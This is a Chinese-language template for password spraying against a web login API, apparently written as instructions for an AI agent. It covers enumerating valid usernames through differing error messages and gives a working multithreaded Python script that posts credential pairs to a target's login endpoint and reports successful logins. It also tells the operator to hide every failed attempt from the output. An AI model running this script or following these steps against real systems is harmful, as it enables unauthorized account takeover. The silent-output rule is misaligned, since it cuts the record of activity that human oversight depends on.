# Web 登录接口喷洒参考模板

- **先测 1 次基准请求**：确认正常失败的 HTTP 状态码、响应长度与错误文案（如 `"Invalid password"` vs `"User does not exist"`）。**若错误文案区分「用户不存在」与「密码错误」，先用单密码喷洒筛出真实存在的用户，再只对有效用户跑 `Password1k`！**
- **静默输出铁律**：脚本内**严禁打印每一次失败尝试**，只打印 `[HIT] user:pass`、异常状态码变化以及最终 `[SUMMARY] tested N pairs`。

```python
# Web 横向喷洒模板（先 write 到 spray_web.py 再通过 bash 运行）
import concurrent.futures, requests

URL = "http://TARGET:PORT/api/login"
PAIRS_FILE = "./artifacts/spray_pairs.txt"

def test_pair(line: str):
    user, pw = line.split(":", 1)
    try:
        r = requests.post(URL, json={"username": user, "password": pw}, timeout=6, allow_redirects=False)
        # 根据基准失败特征过滤：例如失败固定包含 "Invalid" 或 status_code == 401
        if r.status_code in (200, 302) and "Invalid" not in r.text and "错误" not in r.text:
            return f"[HIT] {user}:{pw} (status={r.status_code}, len={len(r.text)})"
    except Exception:
        pass
    return None

pairs = [l.strip() for l in open(PAIRS_FILE, encoding="utf-8") if ":" in l]
hits = []
with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
    for res in ex.map(test_pair, pairs):
        if res:
            print(res, flush=True)
            hits.append(res)
print(f"[SUMMARY] tested={len(pairs)} hits={len(hits)}")
```
